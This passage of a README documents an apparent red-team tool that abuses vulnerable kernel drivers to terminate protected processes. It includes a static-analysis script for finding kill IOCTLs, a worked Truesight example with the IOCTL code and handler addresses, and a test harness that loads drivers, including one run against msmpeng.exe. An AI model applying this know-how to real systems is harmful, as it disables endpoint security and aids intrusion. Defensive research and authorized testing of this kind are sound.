  a normalized `sub reg, 0xBASE` chain (then `c = BASE + small offset`, which
  survives even when the full constant is not present as a single immediate)
  or a full-code `mov/cmp reg, 0xCODE` branch.
- **reachesSink(c)** — the handler of `c` (window after the branch, plus one
  level of local helper functions) reaches a kill sink:
  `ZwTerminateProcess` / `NtTerminateProcess` / `PsLookupProcessByProcessId` /
  APC injection — imported directly or runtime-resolved
  (string → `MmGetSystemRoutineAddress` → global → `call [global]`).

`node tools\drvre.js driver\<X>.sys` prints the verdict (MINIFILTER /
RAW-DEVICE / HYBRID / NO-DEVICE), kill-primitive score, exact dispatch tables
(`code -> handler`), runtime-resolved sinks and `candidateIoctls` ranked by
confidence (JSON export for batch analysis: `--json` / `--batch --jsondir`).

Worked example (Truesight, 12.12.2026): the kill IOCTL `0x22E044` was **not**
in either `sub-base` chain (`0x22dc00`, `0x22e048`), but in a third
full-code branch: `mov eax,0x22e044; je 0x1400018bc` → `0x140001690`
(DWORD PID from buffer) → `0x140002b7c` = open → `ZwTerminateProcess(h,0)`
→ close, all three primitives runtime-resolved. All three predicates
verified → PASS ×2.

## Testing

Automated harness in `tests\test.ps1` (run as Administrator, ideally on a VM snapshot):

```powershell
.\tests\test.ps1                          # all variants
.\tests\test.ps1 -Variant CcProtect,ardrv # specific variants
.\tests\test.ps1 -Ppl                     # PPL victim (msmpeng.exe if running)
```

For each variant the harness: `sc create/start` the driver -> waits for the DOS
device to appear (drivers create it lazily; up to 12 s, probed with
`devprobe.exe -check`) -> spawns a `tests\victim.exe` victim -> runs
`dist\terminator_<Variant>.exe -proc victim.exe` -> waits -> victim
dead = **PASS** -> `sc stop/delete`. Killer stdout/stderr are captured to
`tests\logs\<variant>.out/.err`. Results are printed and saved to
`tests\results.csv`.

BSOD-risk variants are excluded from the default run; pass `-Danger` to include them.

Result codes:

| Code | Meaning |
|------|---------|
| PASS | victim killed |
| FAIL | driver loaded, kill did not work (check Event Viewer, caller-checks, per-build device names) |
| DRV-FAIL | driver service did not reach RUNNING (code in System log) |
| BYOTC? | BYOTC caller-check variant — needs manual test via hollowing into a genuine image |
| NO-DRIVER / NO-EXE | file missing |

## Disclaimer

> **This tool is for authorized security research and red team exercises only.**
>
> Unauthorized use against systems you do not own or have explicit permission to test is illegal. The author assumes no liability for misuse. Ensure you have written authorization before deploying in any environment.
>
> The vulnerable drivers are intentionally flawed for demonstration purposes and should **never** be deployed in production.
